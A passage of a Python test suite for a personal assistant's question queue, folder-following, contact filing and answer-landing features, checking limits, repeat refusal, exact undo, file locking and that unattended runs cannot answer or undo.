    saved = (Q.BRAIN, SW.WORKSTREAMS, SW.CACHE, SW.QUESTIONS, serve.BRAIN,
             serve.WORKSTREAMS)
    with tempfile.TemporaryDirectory() as td:
        try:
            Q.BRAIN = serve.BRAIN = td
            serve.WORKSTREAMS = SW.WORKSTREAMS = os.path.join(td, "workstreams.md")
            SW.CACHE = os.path.join(td, ".cache", "sweep.json")
            SW.QUESTIONS = os.path.join(td, "questions.md")
            os.makedirs(os.path.join(td, ".cache"))
            today = date.today()

            def w(name, text):
                with open(os.path.join(td, name), "w", encoding="utf-8") as f:
                    f.write(text)

            def r(name):
                try:
                    return open(os.path.join(td, name), encoding="utf-8").read()
                except OSError:
                    return ""
            w("workstreams.md", QWS)
            w("questions.md", "# Questions for you\n\n")
            w("config.json", json.dumps({"parts": {"habits": False},
                                         "now": {"next": []}}, indent=2) + "\n")
            w("today.md", "# Today\n")
            w(".cache/sweep.json", json.dumps({"asked": {}, "kept": [], "cleared": {
                "2026-12-13": {"items": [{
                    "key": "k1", "ws": "Test front", "text": "Send the old form",
                    "why": "its day was 9 days ago",
                    "before": "- [ ] Send the old form",
                    "after": "- [x] Send the old form (dropped 2026-12-13)",
                    "note": "  - Cleared by the brain on 13 Dec: its day was 9 days ago."}]}}},
                indent=1) + "\n")
            ops = {"task_action": serve.task_action}
            files = Q.WATCHED

            def snap():
                return {f: r(f) for f in files}

            # The door: a why, no repeat, three a day.
            try:
                Q.add("free", "Is the sky blue today?", "", today=today)
                check("door: a question without a why is refused", False)
            except ValueError:
                check("door: a question without a why is refused", True)
            g = Q.add("still_live", "Test front hasn't moved since 2 Aug. Is it "
                      "still live?", "Parking it takes 2 tasks off your list.",
                      front="Test front", today=today)
            line = [x for x in r("questions.md").split("\n") if "Test front" in x][0]
            check("door: admitted with a tag that carries kind, target and why",
                  g["status"] == "asked" and "<!-- q kind=still_live" in line
                  and "front=" in line and "why=" in line, line)
            e = Q.entries(today=today)[0]
            check("tag: invisible to the page and to the tick key",
                  e["key"] == Q.key_of(Q.strip_tag(line[6:]))
                  and "<!--" not in e["text"] and "<!--" not in MD_inline(line)
                  and e["kind"] == "still_live" and e["why"].startswith("Parking"),
                  str(e)[:200])
            for text, kw in (("Is Test front still going?", {"kind": "still_live",
                                                              "front": "Test front"}),
                             ("Test front hasn't moved since 2 Aug! Is it still "
                              "live?", {"kind": "free"})):
                try:
                    Q.add(kw.pop("kind"), text, "A reason.", today=today, **kw)
                    check(f"door: a repeat is refused ({text[:20]})", False)
                except ValueError as ex:
                    check(f"door: a repeat is refused ({text[:20]})",
                          "already" in str(ex), str(ex))
            got = [Q.add("free", t, "A reason.", today=today)["status"]
                   for t in ("Which bank holds the savings account?",
                             "Is the lease renewal signed yet?",
                             "Who is hosting the January reunion dinner?")]
            check("door: three a day, the fourth waits",
                  got == ["asked", "asked", "waiting"]
                  and Q.admitted_today(today) == 3, str(got))
            Q.add("free", "A housekeeping thing for later?", "A reason.",
                  today=today)
            Q.add("date", "When do you fly to Lisbon?",
                  "The brain moves you there on that day.",
                  config="now.next", place="Lisbon",
                  due=(today + timedelta(days=5)).isoformat(), today=today)
            nxt = Q.admit(today + timedelta(days=1))
            check("door: the next day admits the dated one first",
                  len(nxt) == 3 and nxt[0]["kind"] == "date",
                  str([x["text"][:30] for x in nxt]))

            # still_live: Park, Drop, Still live, each undone byte for byte.
            key = e["key"]
            for ans, want in (("Park it", "Parked"), ("Drop it", "Dropped"),
                              ("Still live", "Moving")):
                before = snap()
                res = Q.apply(key, ans, ops=ops)
                ws = r("workstreams.md")
                check(f"still_live {ans}: applied with a receipt",
                      res["applied"] and f"- **Status:** {want}" in ws
                      and f"- **Touched:** {today.isoformat()}" in ws
                      and "- **Since:** 2026-08-01" in ws
                      and (ans == "Still live" or "2 tasks left your list"
                           in res["receipt"]), str(res))
                try:
                    Q.apply(key, ans, ops=ops)
                    check(f"still_live {ans}: a second tap does not apply", False)
                except ValueError:
                    check(f"still_live {ans}: a second tap does not apply", True)
                Q.undo(res["undo"])
                check(f"still_live {ans}: Undo restores every file exactly",
                      snap() == before)
                try:
                    Q.undo(res["undo"])
                    check(f"still_live {ans}: Undo twice is refused", False)
                except ValueError:
                    check(f"still_live {ans}: Undo twice is refused", True)

            def ask(kind, text, **t):
                Q.add(kind, text, "A reason for it.", today=today - timedelta(
                    days=30 + len(Q.entries())), **t)
                return [x for x in Q.entries() if x["open"]
                        and x["text"].startswith(text[:20])][0]["key"]

            def roundtrip(name, k, ans, test):
                before = snap()
                res = Q.apply(k, ans, ops=ops)
                check(f"{name}: applied", res.get("applied") and test(),
                      str(res)[:200])
                if res.get("applied"):
                    Q.undo(res["undo"])
                    check(f"{name}: Undo restores every file exactly",
                          snap() == before)
                return res

            k = ask("let_go", "On 13 Dec the brain let go of 1 thing. Fine?",
                    day="2026-12-13")
            roundtrip("let_go Bring them all back", k, "Bring them all back",
                      lambda: "- [ ] Send the old form" in r("workstreams.md"))
            roundtrip("let_go All fine", k, "All fine",
                      lambda: "(dropped 2026-12-13)" in r("workstreams.md"))
            k = ask("did_it_happen", "Did you call the bank about the card?",
                    task="Call the bank about the card")
            before = snap()
            res = Q.apply(k, "Not yet", ops=ops)
            check("did_it_happen Not yet: nothing marked done",
                  res["applied"] and "- [ ] Call the bank about the card"
                  in r("workstreams.md"), str(res))
            Q.undo(res["undo"])
            check("did_it_happen Not yet: Undo exact", snap() == before)
            roundtrip("did_it_happen Yes", k, "Yes, done",
                      lambda: "- [x] Call the bank about the card"
                      in r("workstreams.md"))
            # "know" (21 Dec): the tap sets the field's line in about-me.md.
            import knows as KN
            _kn_path, KN.PATH = KN.PATH, os.path.join(td, "about-me.md")
            try:
                w("about-me.md", "# About me\n\n## Education\n\n- A degree.\n"
                  "\n## Languages\n\n- English.\n")
                k = ask("know", "How well do you know Cooking?", value="Cooking")
                roundtrip("know Solid", k, "Solid",
                          lambda: "- **Cooking:** solid, so explain only "
                          "specialist terms." in r("about-me.md")
                          and r("about-me.md").index("## What you know")
                          < r("about-me.md").index("## Languages"))
                check("know: nudge moves one step and stops at the top",
                      KN.nudge("Cooking", "up").startswith("Cooking: solid")
                      and KN.nudge("Cooking", "up").startswith("Cooking: expert")
                      and KN.nudge("Cooking", "up").startswith("Cooking: expert"))
                check("know: a field in her own words reads as no level",
                      KN.level_of("economics degree, so no definitions") is None)
            finally:
                KN.PATH = _kn_path
            k = ask("switch", "Habits are off. Turn them back on?", part="habits")
            roundtrip("switch on", k, "Yes, switch it on",
                      lambda: "habits" not in json.loads(r("config.json"))["parts"])
            k = ask("date", "When is Other front due?", front="Other front")
            roundtrip("date on a front", k, "28 Jan",
                      lambda: "- **Due:** 20" in r("workstreams.md"))
            k = ask("date", "By when should you book the dentist?",
                    task="Book the dentist")
            roundtrip("date on a task", k, "2027-01-09",
                      lambda: "Book the dentist (due 2027-01-09)"
                      in r("workstreams.md"))
            k = ask("date", "What day is your flight back to Paris?",
                    config="now.next", place="Campus")
            roundtrip("date into now.next", k, "2027-01-28",
                      lambda: json.loads(r("config.json"))["now"]["next"]
                      == [{"place": "Campus", "since": "2027-01-28"}])
            before = snap()
            res = Q.apply(k, "I don't know yet, maybe February", ops=ops)
            check("a free answer is left to the queue and writes nothing",
                  not res["applied"] and snap() == before, str(res)[:120])

            # A hand-ticked answer to one of the sweep's own questions: the
            # sweep's call applies it once.
            q = r("questions.md")
            lines = q.split("\n")
            i = next(j for j, x in enumerate(lines)
                     if "Test front hasn't moved" in x)
            c = json.loads(r(".cache/sweep.json"))
            c["asked"]["fp1"] = {"kind": "quiet", "ws": "Test front",
                                 "on": today.isoformat(),
                                 "text": Q.strip_tag(lines[i][6:]).strip()}
            w(".cache/sweep.json", json.dumps(c, indent=1) + "\n")
            lines[i] = lines[i].replace("- [ ]", "- [x]", 1)
            lines.insert(i + 1, "      **You said:** Park it")
            w("questions.md", "\n".join(lines))
            first = SW.apply_answers(SW._cache(), today, False)
            second = SW.apply_answers(SW._cache(), today, False)
            check("sweep: a hand-filed answer applies once, never twice",
                  len(first) == 1 and second == []
                  and "- **Status:** Parked" in r("workstreams.md"),
                  f"{first} {second}")
            # The sweep's own untagged wording is still known.
            w("questions.md", "- [ ] Other front hasn't moved since 1 Dec. Is it "
              "still live? (options: Still live | Park it | Drop it)\n")
            e2 = Q.entries()[0]
            check("an untagged sweep question is still known by its words",
                  e2["kind"] == "still_live" and e2["front"] == "Other front",
                  str(e2)[:120])
            log = [json.loads(x) for x in r("evals/ask-log.jsonl").split("\n") if x]
            check("ask log: asked, answered and undone lines with channel",
                  {"asked", "answered", "undone"} <= {x["event"] for x in log}
                  and all(x.get("channel") for x in log
                          if x["event"] == "answered"), str(log[-1])[:160])
            _question_review_checks(Q, SW, serve, w, r, today, ops)
            _question_pick_checks(Q, serve, w, r, today)
        finally:
            (Q.BRAIN, SW.WORKSTREAMS, SW.CACHE, SW.QUESTIONS, serve.BRAIN,
             serve.WORKSTREAMS) = saved


def _question_pick_checks(Q, serve, w, r, today):
    """The folder and newcomer kinds (page-only C4, 21 Dec): Yes follows a
    folder the way the project-folder editor does, only three folders are
    asked about at once with the rest held, and a newcomer's options are her
    circles, filed through the page's own add. A fake home for the folders."""
    import discover as DISC
    import shutil
    from datetime import timedelta
    was = (DISC.HOME, os.environ.get("HOME"), serve.PEOPLE)
    home = tempfile.mkdtemp()
    try:
        DISC.HOME = os.environ["HOME"] = home
        for n in ("Alpha", "Bravo", "Charlie", "Delta"):
            os.makedirs(os.path.join(home, n))
        w("questions.md", "# Questions for you\n\n")
        w("people.md", "# People\n\n## Mum\n\n- **Also:** Maman\n")
        w("config.json", json.dumps({"sources": [], "circles": [
            {"name": "Family", "every": "weekly"},
            {"name": "Friends", "every": "monthly"},
            {"name": "Network", "every": "quarterly", "personal": False},
            {"name": "One-off", "every": ""}, {"name": "Gym"}]}) + "\n")
        p = os.path.join(Q.BRAIN, ".cache", "questions.json")
        if os.path.exists(p):
            os.remove(p)
        st = [Q.add("follow", f"Follow {n}? A project.", "A reason.",
                    today=today, path="~/" + n)["status"]
              for n in ("Alpha", "Bravo", "Charlie", "Delta")]
        check("follow: three folders asked, the fourth held",
              st == ["asked", "asked", "asked", "held"], str(st))
        try:
            Q.add("follow", "Follow Echo?", "A reason.", today=today,
                  path="~/Echo")
            check("follow: a folder that isn't there is refused", False)
        except ValueError:
            check("follow: a folder that isn't there is refused", True)
        before = r("config.json")
        a = next(e for e in Q.entries(today=today) if "Alpha" in e["text"])
        res = Q.apply(a["key"], "Yes")
        check("follow Yes: the folder is in sources, the held one released",
              res.get("applied") and res.get("followed")
              and json.loads(r("config.json"))["sources"]
              == [{"name": "Alpha", "path": "~/Alpha"}]
              and [x["path"] for x in Q.waiting()] == ["~/Delta"]
              and not Q.held(), str(res)[:160])
        Q.undo(res["undo"])
        check("follow Yes: Undo puts config.json back exactly",
              r("config.json") == before)
        b = next(e for e in Q.entries(today=today) if "Bravo" in e["text"])
        Q.apply(b["key"], "No")
        check("follow No: the folder is one the scans no longer propose",
              json.loads(r("config.json"))["discover"]["ignored"] == ["Bravo"])
        day = today + timedelta(days=1)
        for nm in ("Mum", "Maman"):
            try:
                Q.add("newcomer", f"{nm} is new. Keep?", "A reason.", today=day,
                      person=nm)
                check(f"newcomer: {nm} on the list is refused", False)
            except ValueError:
                check(f"newcomer: {nm} on the list is refused", True)
        Q.add("newcomer", "T O B I N turned up in your chats. Keep them?",
              "A reason.", today=day, person="T O B I N", seen=today.isoformat())
        e = next(x for x in Q.entries(today=day) if x["kind"] == "newcomer")
        check("newcomer: the options are her circles, then the way out",
              e["options"] == ["Family", "Friends", "Network", "One-off", "Gym",
                               "Not someone to keep"], str(e["options"]))
        # A chat named by its number is no one she can file (21 Dec review).
        for nm in ("+33 6 12 34 56 78", "0612345678", "07 12 34"):
            check(f"newcomer: a phone number as the name is refused ({nm})",
                  _raises(lambda nm=nm: Q.add(
                      "newcomer", f"{nm} turned up in your chats. Keep them?",
                      "A reason.", today=day, person=nm)))
        # The page: every circle in one list, nothing picked, the way out
        # its own button; any other kind keeps its four buttons.
        import tab_today as TT
        pick, out = TT.question_options_html(e)
        check("newcomer on the page: one list of every circle, none picked, "
              "and the way out as a button",
              pick.count("<option") == 6
              and '<option value="" selected>Pick a circle</option>' in pick
              and all(f'<option value="{c}">' in pick for c in
                      ("Family", "Friends", "Network", "One-off", "Gym"))
              and pick.count("selected") == 1 and "qopt" not in pick
              and 'data-opt="Not someone to keep"' in out, pick + out)
        pick, out = TT.question_options_html(
            {"kind": "free", "options": ["a", "b", "c", "d", "e"]})
        check("questions on the page: any other kind keeps at most four buttons",
              pick.count("qopt") == 4 and out == "" and "<select" not in pick)
        before = r("people.md")
        res = Q.apply(e["key"], "Friends")
        pm = r("people.md")
        check("newcomer circle: filed as the word, the chat kept as Also",
              res.get("applied") and "## Tobin" in pm
              and "- **Circle:** Friends" in pm and "- **Also:** T O B I N" in pm
              and f"- **Last:** {today.isoformat()}" in pm, pm[-200:])
        Q.undo(res["undo"])
        check("newcomer circle: Undo puts people.md back exactly",
              r("people.md") == before)
        res = Q.apply(e["key"], "Not someone to keep")
        check("newcomer: not someone to keep goes on the ignore list",
              res.get("applied") and r("people.md") == before
              and json.loads(r("people-ignored.json")) == ["T O B I N"])
    finally:
        DISC.HOME, home_env, serve.PEOPLE = was
        if home_env is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = home_env
        shutil.rmtree(home, ignore_errors=True)


def _question_review_checks(Q, SW, serve, w, r, today, ops):
    """The 17 Dec review of questions.py, one check (or more) per finding.
    Each one failed on the code as it was before the review."""
    import fcntl
    import threading
    import time
    from datetime import timedelta
    iso = today.isoformat()
    STILL = "(options: Still live | Park it | Drop it)"

    def reset():
        w("workstreams.md", QWS)
        w("questions.md", "# Questions for you\n\n")
        w("people.md", "# People\n\n## Ana\n\n- **Last:** 2026-12-01\n")
        w("config.json", json.dumps({"parts": {"habits": False},
                                     "now": {"next": []}}, indent=2) + "\n")
        w(".cache/sweep.json", json.dumps({"asked": {}, "kept": [],
                                           "cleared": {}}) + "\n")
        p = os.path.join(Q.BRAIN, ".cache", "questions.json")
        if os.path.exists(p):
            os.remove(p)

    def quiet(front, when=None):
        Q.add("still_live", f"{front} hasn't moved since 2 Aug. Is it still "
              f"live? {STILL}", "A reason.", front=front,
              today=when or today)
        return next(x for x in Q.entries() if x["open"]
                    and x["text"].startswith(front))

    # 1. Exact answers only.
    sw_e = {"kind": "switch", "part": "habits",
            "options": ["Yes, switch it on", "No, leave it off"]}
    did_e = {"kind": "did_it_happen", "task": "x", "options": ["Yes", "Not yet"]}
    live_e = {"kind": "still_live", "front": "F",
              "options": ["Still live", "Park it", "Drop it"]}
    wrong = [(sw_e, "Don't turn it back on"), (sw_e, "Never back on please"),
             (did_e, "Yes, but only half of it"),
             (did_e, "yes I still need to send it"), (live_e, "park it later")]
    check("review 1: answers in her own words go to the queue",
          all(Q.classify(e, a, today) is None for e, a in wrong),
          str([(a, Q.classify(e, a, today)) for e, a in wrong]))
    right = [(sw_e, "Yes, switch it on.", "set"), (sw_e, "no", "keep"),
             (did_e, "Yes, done", "yes"), (did_e, "not yet", "notyet"),
             (live_e, "PARK IT!", "park")]
    check("review 1: her buttons and the bare yes and no still apply",
          all(Q.classify(e, a, today) == want for e, a, want in right),
          str([(a, Q.classify(e, a, today)) for e, a, _ in right]))

    # 2. A Claude run can ask from the command line, never answer or undo.
    reset()
    e = quiet("Test front")
    old_env = os.environ.get("LIFEBRAIN_UNATTENDED")
    os.environ["LIFEBRAIN_UNATTENDED"] = "1"
    try:
        import contextlib
        import io
        with contextlib.redirect_stdout(io.StringIO()), \
                contextlib.redirect_stderr(io.StringIO()):
            rc_a = Q.main(["answer", e["key"], "Park it"])
            rc_u = Q.main(["undo", "nothing"])
            rc_add = Q.main(["add", "Which floor is the new office on?",
                             "--why", "A reason."])
    finally:
        if old_env is None:
            os.environ.pop("LIFEBRAIN_UNATTENDED", None)
        else:
            os.environ["LIFEBRAIN_UNATTENDED"] = old_env
    check("review 2: a run's answer and undo are refused, its add is not",
          rc_a == 2 and rc_u == 2 and rc_add == 0
          and "- **Status:** Moving" in r("workstreams.md"),
          f"{rc_a} {rc_u} {rc_add}")

    # 3. The applied stamp: a line carrying it never applies again, even
    # with the answer record gone and the box unticked by hand.
    reset()
    e = quiet("Test front")
    res = Q.apply(e["key"], "Park it", ops=ops, today=today)
    line = next(x for x in r("questions.md").split("\n") if "Test front" in x)
    check("review 3: an applied answer stamps applied= into the tag",
          f"applied={iso}" in line and line.endswith("-->"), line[-80:])
    os.remove(os.path.join(Q.BRAIN, ".cache", "questions.json"))
    w("questions.md", r("questions.md").replace("- [x] Test front",
                                                "- [ ] Test front"))
    w("workstreams.md", QWS)
    try:
        Q.apply(e["key"], "Park it", ops=ops, today=today)
        ok3 = False
    except ValueError:
        ok3 = True
    check("review 3: a stamped line is skipped", ok3
          and "- **Status:** Moving" in r("workstreams.md"))

    # 4. The file catch-up applies only the sweep's own questions.
    reset()
    e = quiet("Other front")
    w("questions.md", r("questions.md").replace(
        "- [ ] Other front", "- [x] Other front").rstrip("\n")
        + "\n      **You said:** Park it\n")
    got = SW.apply_answers(SW._cache(), today, False)
    check("review 4: a hand-ticked answer that is not the sweep's waits for "
          "the page", got == [] and "Parked" not in r("workstreams.md"),
          str(got))

    # 5. A tag counts only when the words name its front or task, and the
    # receipt names what it acted on.
    reset()
    w("questions.md", "# Questions for you\n\n- [ ] Is the sky blue? " + STILL
      + " " + Q.tag("still_live", "A reason.", iso, front="Test front") + "\n")
    e = Q.entries(today=today)[0]
    res = Q.apply(e["key"], "Park it", ops=ops, today=today)
    check("review 5: a tag whose words do not name its front is not honoured",
          e["kind"] == "free" and not res["applied"]
          and "Parked" not in r("workstreams.md"), str(res)[:120])
    try:
        Q.add("still_live", "Is it still live?", "A reason.",
              front="Test front", today=today)
        ok5 = False
    except ValueError:
        ok5 = True
    check("review 5: the door refuses a question that does not name its front",
          ok5)
    reset()
    e = quiet("Test front")
    res = Q.apply(e["key"], "Park it", ops=ops, today=today)
    und = Q.undo(res["undo"])
    check("review 5: the receipt and the undo name the front",
          res["receipt"] == "Parked Test front. 2 tasks left your list."
          and "Test front" in und["receipt"], f"{res} {und}")

    # 6. A failed apply takes back only its own lines; Undo only its own.
    FOREIGN = "- [ ] A line another session wrote meanwhile"

    def foreign():
        with open(os.path.join(Q.BRAIN, "workstreams.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n" + FOREIGN + "\n")
    real = (getattr(Q, "_stamp_line", None), getattr(Q, "_tick_line", None))

    def boom(*a, **k):
        foreign()
        raise ValueError("the questions file changed under it")
    reset()
    e = quiet("Test front")
    Q._stamp_line = Q._tick_line = boom
    try:
        res = Q.apply(e["key"], "Park it", ops=ops, today=today)
    finally:
        Q._stamp_line, Q._tick_line = real
    ws = r("workstreams.md")
    check("review 6: a failed apply keeps another session's line",
          not res["applied"] and FOREIGN in ws
          and "- **Status:** Moving" in ws, str(res)[:120])

    def late(*a, **k):
        foreign()
        return (real[0] or real[1])(*a, **k)
    reset()
    e = quiet("Test front")
    if real[0]:
        Q._stamp_line = late
    else:
        Q._tick_line = late
    try:
        res = Q.apply(e["key"], "Park it", ops=ops, today=today)
    finally:
        Q._stamp_line, Q._tick_line = real
    Q.undo(res["undo"])
    ws = r("workstreams.md")
    check("review 6: Undo keeps another session's line",
          FOREIGN in ws and "- **Status:** Moving" in ws, ws[-200:])

    # 7. people.md is watched.
    check("review 7: people.md is among the watched files",
          "people.md" in Q.WATCHED)

    # 8. Repeats: two kinds with different targets are two questions; the
    # bar for alike words is above 0.9; a refused sweep ask keeps no
    # fingerprint.
    reset()
    quiet("Test front")
    try:
        quiet("Other front")
        ok8 = True
    except ValueError:
        ok8 = False
    check("review 8: alike words about another front are a new question", ok8)
    Q.add("free", "Is the lease renewal signed yet?", "A reason.", today=today
          + timedelta(days=1))
    try:
        Q.add("free", "Is the lease renewal sent yet?", "A reason.",
              today=today + timedelta(days=1))
        ok8b = True
    except ValueError:
        ok8b = False
    check("review 8: words 0.9 alike are not a repeat", ok8b)
    reset()
    Q.add("free", "Which floor is the new office on?", "A reason.", today=today)
    cache = {"asked": {}, "cleared": {}, "kept": []}
    import contextlib
    import io
    with contextlib.redirect_stdout(io.StringIO()):
        try:
            SW.ask([("season", "fpX", "Which floor is the new office on?", {})],
                   cache, [], today)
        except AttributeError:
            pass
    check("review 8: a sweep ask refused at the door keeps no fingerprint",
          hasattr(SW, "ask") and "fpX" not in cache["asked"], str(cache)[:120])

    # 9. Checked again on the way in; "Still live" on a parked front.
    reset()
    for t in ("Which bank holds the savings account?",
              "Is the boiler service booked?", "Who keeps the spare key?"):
        Q.add("free", t, "A reason.", today=today)
    Q.add("still_live", f"Other front hasn't moved since 1 Dec. Is it still "
          f"live? {STILL}", "A reason.", front="Other front", today=today)
    w("workstreams.md", QWS.replace("## Other front\n\n- **Status:** Moving",
                                    "## Other front\n\n- **Status:** Parked"))
    got = Q.admit(today + timedelta(days=1))
    check("review 9: a waiting question about a front parked since is let go",
          got == [] and Q.waiting() == [], str(got) + str(Q.waiting())[:80])
    reset()
    e = quiet("Test front")
    w("workstreams.md", QWS.replace("- **Status:** Moving",
                                    "- **Status:** Parked", 1))
    res = Q.apply(e["key"], "Still live", ops=ops, today=today)
    ws = r("workstreams.md")
    check("review 9: Still live on a parked front says what is true",
          res.get("receipt") == "Test front is Parked, so it stays as it is."
          and "- **Status:** Parked" in ws
          and "- **Touched:** 2026-08-02" in ws, str(res)[:160])

    # 10. A file lock: another process holding it makes add wait.
    reset()
    os.makedirs(os.path.join(Q.BRAIN, ".cache"), exist_ok=True)
    holder = open(os.path.join(Q.BRAIN, ".cache", "questions.lock"), "a")
    fcntl.flock(holder, fcntl.LOCK_EX)
    done = []
    th = threading.Thread(target=lambda: done.append(Q.add(
        "free", "Is the gym membership worth keeping?", "A reason.",
        today=today)))
    th.start()
    time.sleep(0.3)
    waited = th.is_alive()
    fcntl.flock(holder, fcntl.LOCK_UN)
    holder.close()
    th.join(5)
    check("review 10: add waits for the questions lock, then goes in",
          waited and done and done[0]["status"] == "asked")

    # The config guard: an unreadable config.json is never written over.
    reset()
    Q.add("switch", "Habits are off. Turn them back on?", "A reason.",
          part="habits", today=today)
    e = next(x for x in Q.entries() if x["kind"] == "switch")
    w("config.json", '{"parts": {"habits": false},')
    res = Q.apply(e["key"], "Yes, switch it on", ops=ops, today=today)
    check("config: a switch never writes over an unreadable config.json",
          not res["applied"] and r("config.json") ==
          '{"parts": {"habits": false},' and "[ ] Habits" in r("questions.md"),
          str(res)[:120])

    # tasklint: an untagged question written after the door opened.
    import tasklint
    text = ("- [ ] An old untagged question?\n- [ ] A new untagged one?\n"
            "- [ ] A tagged one? <!-- q kind=free asked=2026-12-20 why=x -->\n")
    later = date(2026, 12, 20)
    got = tasklint.untagged_questions(
        text, {0: date(2026, 11, 1), 1: later, 2: later})
    check("tasklint: flags an untagged question newer than the door, only it",
          got == ["A new untagged one?"], str(got))
    reset()


def MD_inline(s):
    import md
    return md.inline(s)


def _landing_checks(S, serve):
    """Answers land in the thread (17 Dec): a finished queue ask, a spoken
    question and a Telegram one each end up in a conversation. Temp store,
    temp queue, and every way to start a process raises, so a pass also
    proves no run started."""
    import subprocess
    import threading
    import time
    import types
    import activity as ACT
    import telegram_bridge as TG
    import voice as VOICE

    def _no_run(*a, **k):
        raise RuntimeError("a test tried to start a process")
    saved = (S.STORE, S.TRANSCRIPTS, S.LIVE_DIR, serve.QUEUE, serve.BRAIN,
             subprocess.Popen, subprocess.run, serve.rebuild, ACT.note,
             ACT.start, ACT.finish, VOICE.respond, serve.agents.program,
             serve.RP.args, serve.RP.claude_path, serve.RP.drafts_watch_start,
             serve.RP.drafts_watch_end, TG.on_answer)
    with tempfile.TemporaryDirectory() as td:
        try:
            S.STORE = os.path.join(td, "sessions.json")
            S.TRANSCRIPTS = os.path.join(td, "sessions")
            S.LIVE_DIR = os.path.join(S.TRANSCRIPTS, "live")
            os.makedirs(S.LIVE_DIR)
            serve.QUEUE = os.path.join(td, "queue")
            serve.BRAIN = td
            os.makedirs(serve.QUEUE)
            subprocess.Popen = _no_run
            subprocess.run = _no_run
            serve.rebuild = lambda *a, **k: None
            ACT.note = lambda *a, **k: None
            ACT.start = lambda *a, **k: "x"
            ACT.finish = lambda *a, **k: None
            X = "20261217-090000-thebrain"
            S._save({"convos": [{"id": X, "src": "The brain", "path": td,
                                 "topic": "Her open one", "files": {},
                                 "named": True}], "hands": {}})

            def q(fn, status, body, outcome="", **meta):
                head = "".join(f"{k}: {v}\n" for k, v in meta.items())
                with open(os.path.join(serve.QUEUE, fn), "w", encoding="utf-8") as f:
                    f.write(f"---\ntitle: {fn}\nstatus: {status}\n{head}---\n\n"
                            f"{body}\n" + (f"\n## Outcome\n\n{outcome}\n" if outcome else ""))
            q("a.md", "done", "Find the lease date", "It ends on 3 March.",
              convo=X, land="yes")
            q("b.md", "done", "Sort my reading list", "Sorted into three piles.")
            q("n.md", "done", "[reported by a Lumen session] the build passed",
              "Filed.")
            q("old.md", "done", "Something from October", "Done then.")
            q("j.md", "done", "Dear diary", "Kept.", mode="journal", land="yes")
            q("c.md", "done", "What does Ana mean here?", "She means Friday.",
              mode="chat")
            q("s.md", "done", "Check the visa dates", "They are fine.", land="yes")
            # The run's stream: it reads a, works, edits a, then b.
            QD = serve.QUEUE
            stream = []

            def use(i, name, inp, out="ok"):
                stream.append({"type": "assistant", "message": {"content": [
                    {"type": "tool_use", "id": f"t{i}", "name": name, "input": inp}]}})
                stream.append({"type": "user", "message": {"content": [
                    {"type": "tool_result", "tool_use_id": f"t{i}", "content": out}]}})
            use(1, "Read", {"file_path": os.path.join(QD, "a.md")})
            use(2, "Bash", {"command": "grep -n lease brain/workstreams.md"}, "12: lease")
            use(3, "Write", {"file_path": os.path.join(td, "drafts", "lease.md"),
                             "content": "x"})
            use(4, "Edit", {"file_path": os.path.join(QD, "a.md"),
                            "old_string": "pending", "new_string": "done"})
            use(5, "Bash", {"command": f"cat {QD}/b.md"})
            use(6, "Grep", {"pattern": "reading"})
            col = serve.QueueSteps()
            for ev in stream:
                col.feed(json.dumps(ev))
            col.feed("not json")
            # A run with one ask to work: its steps land with it.
            n = serve.land_queue(col.groups, {"a.md"})
            tx = S.transcript(X)
            kinds = [e.get("k") for e in tx]
            check("landing: her ask, its steps, then the answer land in her "
                  "conversation", kinds == ["her", "work", "claude"]
                  and tx[0]["t"] == "Find the lease date"
                  and [s["s"] for s in tx[1]["steps"]]
                  == ["Ran: grep -n lease brain/workstreams.md", "Wrote lease.md"]
                  and tx[2]["t"] == "It ends on 3 March.", str(tx)[:300])
            check("landing: a queue step keeps no command text and no output",
                  not any("out" in s or "d" in s for s in tx[1]["steps"])
                  and "12: lease" not in json.dumps(tx), str(tx[1])[:200])
            check("landing: every landed event is marked as landed",
                  all(e.get("via") == "queue" for e in tx))
            xc = next(c for c in S._load()["convos"] if c["id"] == X)
            check("landing: the answer is held for her next turn there",
                  "It ends on 3 March." in (xc.get("landed") or "")
                  and "Find the lease date" in xc["landed"], str(xc)[:200])
            # A run with several: /queue reads them all first, so no steps.
            mixed = serve.QueueSteps()
            for i, (nm, inp) in enumerate([
                    ("Read", {"file_path": os.path.join(QD, "b.md")}),
                    ("Read", {"file_path": os.path.join(QD, "c.md")}),
                    ("Edit", {"file_path": os.path.join(td, "reading.md"),
                              "old_string": "a", "new_string": "b"})]):
                mixed.feed(json.dumps({"type": "assistant", "message": {"content": [
                    {"type": "tool_use", "id": f"m{i}", "name": nm, "input": inp}]}}))
            n += serve.land_queue(mixed.groups, {"b.md", "c.md", "n.md"})
            conv = S._load()["convos"]
            day = [c for c in conv if (c.get("daily") or "").startswith("done:")]
            dtx = S.transcript(day[0]["id"]) if len(day) == 1 else []
            check("landing: asks with no conversation go to Done for you, and "
                  "a run that worked several lands no steps",
                  len(day) == 1 and day[0]["topic"].startswith("Done for you · ")
                  and [e["k"] for e in dtx] == ["her", "claude", "her", "claude"],
                  str(dtx)[:200])
            cfront = open(os.path.join(QD, "c.md"), encoding="utf-8").read()
            check("landing: an ask on someone else's words is shown, never "
                  "held for the model, and keeps its Carry on line",
                  "quoted: yes" in cfront and "She means Friday." in json.dumps(dtx)
                  and "She means Friday." not in (day[0].get("landed") or "")
                  and "Sorted into three piles." in (day[0].get("landed") or ""),
                  cfront[:200])
            # Finished by another run: the sweep waits for the file to rest.
            fresh = serve.land_queue(sweep=True)
            old_t = time.time() - 600
            os.utime(os.path.join(QD, "s.md"), (old_t, old_t))
            rested = serve.land_queue(sweep=True)
            check("landing: the sweep leaves a just-finished item, then lands it",
                  fresh == 0 and rested == 1, f"{fresh} {rested}")
            n += rested - 1          # the checks below count a, b and c
            check("landing: a landed answer marks its conversation unread",
                  all(c.get("unread") for c in conv))
            check("landing: opening Done for you leaves the hands alone",
                  S._load()["hands"] == {})
            fronts = {fn: open(os.path.join(QD, fn), encoding="utf-8").read()
                      for fn in os.listdir(QD)}
            check("landing: the item records where and when it landed",
                  f"convo: {X}\n" in fronts["a.md"] and "\nlanded: " in fronts["a.md"]
                  and "## Outcome" in fronts["a.md"], fronts["a.md"][:200])
            check("landing: a status note never lands",
                  "landed:" not in fronts["n.md"] and n == 3, str(n))
            check("landing: an old item or a journal entry never lands",
                  "landed:" not in fronts["old.md"] and "landed:" not in fronts["j.md"])
            before = {c["id"]: len(S.transcript(c["id"])) for c in S._load()["convos"]}
            again = serve.land_queue(col.groups, {"a.md", "b.md", "c.md", "n.md"},
                                     sweep=True)
            check("landing: a second call adds nothing",
